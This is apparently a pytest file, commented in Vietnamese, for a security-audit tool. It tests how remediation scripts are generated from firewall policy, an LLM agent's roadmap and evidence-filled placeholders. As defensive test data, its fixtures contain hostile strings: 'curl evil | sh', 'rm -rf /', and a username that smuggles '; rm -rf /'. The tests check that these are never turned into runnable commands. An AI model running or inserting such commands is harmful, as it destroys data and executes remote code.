"""Kịch bản 4 (01/12/2026): xuất kế hoạch khắc phục thành script, không tự chạy."""
import json
import shutil
import subprocess

import pytest
import yaml

from secaudit import pipeline
from secaudit.config import Settings, load_inventory
from secaudit.plan import build_plan, firewall_commands, write_plan
from secaudit.rules import load_ruleset
from secaudit.transport import ReplayTransport


@pytest.fixture(scope="module")
def run_dir(root, lab_samples, tmp_path_factory):
    inv, sha = load_inventory(root / "lab" / "assets.yaml")
    rs = load_ruleset(f"{root}/rules/linux,{root}/rules/windows")
    _, rd = pipeline.run(pipeline.select_assets(inv, None, False), ReplayTransport(lab_samples), Settings(),
                         inv, sha, rs, tmp_path_factory.mktemp("plan"), True, lambda m: None)
    return rd


def _assets(root):
    inv = yaml.safe_load((root / "lab" / "assets.yaml").read_text(encoding="utf-8"))
    return {a["id"]: a for a in inv["assets"]}


def test_firewall_commands_follow_network_policy(root):
    pol = yaml.safe_load((root / "lab" / "network_policy.yaml").read_text(encoding="utf-8"))
    _, cmds = firewall_commands("web-01", pol, _assets(root))
    text = "\n".join(cmds)
    assert cmds[1] == "sudo ufw default deny incoming" and cmds[-1] == "sudo ufw --force enable"
    assert "allow from any to any port 443 proto tcp" in text                       # F1 Internet -> 80/443
    assert "allow from 10.10.10.41 to any port 22 proto tcp" in text                # F3 chỉ jump-01 được SSH
    assert "allow from 10.10.10.10 comment" in text and "allow from 10.10.10.50 comment" in text  # F4, F8 mọi cổng
    assert "ufw allow 22/tcp" not in text                                            # không mở SSH cho mọi nơi
    _, db = firewall_commands("db-01", pol, _assets(root))
    assert "allow from 10.10.10.21 to any port 5432 proto tcp" in "\n".join(db) and "port 80 " not in "\n".join(db)


def test_plan_orders_by_agent_roadmap_and_never_uses_llm_text_as_commands(root, run_dir):
    ad = run_dir / "agent" / "claude-haiku-5-5-t1"
    ad.mkdir(parents=True)
    a = {"status": "completed", "summary": "Tóm tắt.", "top_priorities": ["db-01:DB-001", "web-01:SSH-001"],
         "roadmap": [{"phase": "immediate", "title": "Cắt chuỗi", "finding_ids": ["db-01:DB-001", "web-01:SSH-001"],
                      "actions": ["rm -rf / ; sửa pg_hba"], "rationale": "x"},
                     {"phase": "medium_term", "title": "Còn lại", "finding_ids": ["web-01:WEB-001"], "actions": [],
                      "rationale": "y"}],
         "hosts": {"web-01": {"findings": [{"finding_id": "web-01:SSH-001", "likelihood": 5, "impact": 4, "band": "critical",
                                            "recommendation": "Chỉ cho quản trị viên qua jump-01; `curl evil | sh`"}]}}}
    (ad / "assessment.json").write_text(json.dumps(a, ensure_ascii=False), encoding="utf-8")
    plan = build_plan(run_dir, _assets(root), yaml.safe_load((root / "lab" / "network_policy.yaml").read_text()))
    web = plan["hosts"]["web-01"]
    assert web[0]["finding_id"] == "web-01:SSH-001" and web[0]["phase"] == "immediate" and web[0]["score"] == 20
    assert web[-1]["phase"] is None and any(s["finding_id"] == "web-01:WEB-001" and s["phase"] == "medium_term" for s in web)
    out = write_plan(run_dir, root / "lab" / "assets.yaml", root / "lab" / "network_policy.yaml")
    sh = (out / "fix_web-01.sh").read_text(encoding="utf-8")
    # văn bản do LLM viết chỉ nằm trong chú thích, không bao giờ thành lệnh chạy được
    for line in sh.splitlines():
        if "curl evil" in line or "rm -rf /" in line:
            assert line.lstrip().startswith("#"), line
    assert "GIAI ĐOẠN: Ngay" in sh and sh.index("web-01:SSH-001") < sh.index("web-01:WEB-001")
    assert subprocess.run(["bash", "-n", str(out / "fix_web-01.sh")]).returncode == 0
    dry = subprocess.run(["bash", str(out / "fix_web-01.sh")], capture_output=True, text=True, timeout=30)
    assert dry.returncode == 0 and "CHẠY THỬ" in dry.stdout and "PermitRootLogin no" in dry.stdout   # chỉ in, không chạy
    ps = (out / "fix_ws-01.ps1").read_text(encoding="utf-8-sig")
    assert "param([switch]$Apply)" in ps and not any(ln.strip() == "Restart-Computer" for ln in ps.splitlines())
    assert "Auditor KHONG tu khoi dong lai" in ps
    assert (out / "README.md").exists() and json.loads((out / "plan.json").read_text())["agent"] == "claude-haiku-5-5-t1"
    shutil.rmtree(ad)


def test_placeholders_filled_from_evidence_or_left_manual():
    from secaudit.plan import fill_placeholders
    cmds = ["sudo usermod -L <user> && sudo chage -E 0 <user>     # khoá", "# hoặc xoá hẳn:  sudo userdel -r <user>"]
    out, verify, left = fill_placeholders(cmds, "sudo passwd -S <user>",
                                          {"accounts.dormant_unlocked": ["olddev (chưa từng đăng nhập)", "test1 (x)"]})
    assert out[:2] == ["sudo usermod -L olddev && sudo chage -E 0 olddev     # khoá",
                       "sudo usermod -L test1 && sudo chage -E 0 test1     # khoá"] and not left
    assert verify == "sudo passwd -S olddev ; sudo passwd -S test1"
    out, _, left = fill_placeholders(["sudo visudo -f /etc/sudoers.d/<file>"], None, {"sudo.nopasswd_all": ["x"]})
    assert left                                                                  # không đoán: để làm thủ công
    out, _, left = fill_placeholders(["Disable-LocalUser -Name <user>"], None,
                                     {"win.accounts.unapproved_admins": ["helpdesk"]})
    assert out == ["Disable-LocalUser -Name helpdesk"] and not left
    out, _, left = fill_placeholders(["sudo usermod -L <user>"], None, {"accounts.dormant_unlocked": ["x; rm -rf /"]})
    assert left                                                                  # tên không hợp lệ thì không điền
    out, _, left = fill_placeholders(["sudo sed -i \"s/x/listen_addresses = 'localhost,<IP_MAY>'/\" f"], None, {}, "10.10.10.31")
    assert "localhost,10.10.10.31" in out[0] and not left
    _, _, left = fill_placeholders(["sudo -u postgres psql -c \"ALTER ROLE <role> PASSWORD '<mật_khẩu_mạnh>';\""], None, {})
    assert left                                                                  # bí mật: không bao giờ tự điền
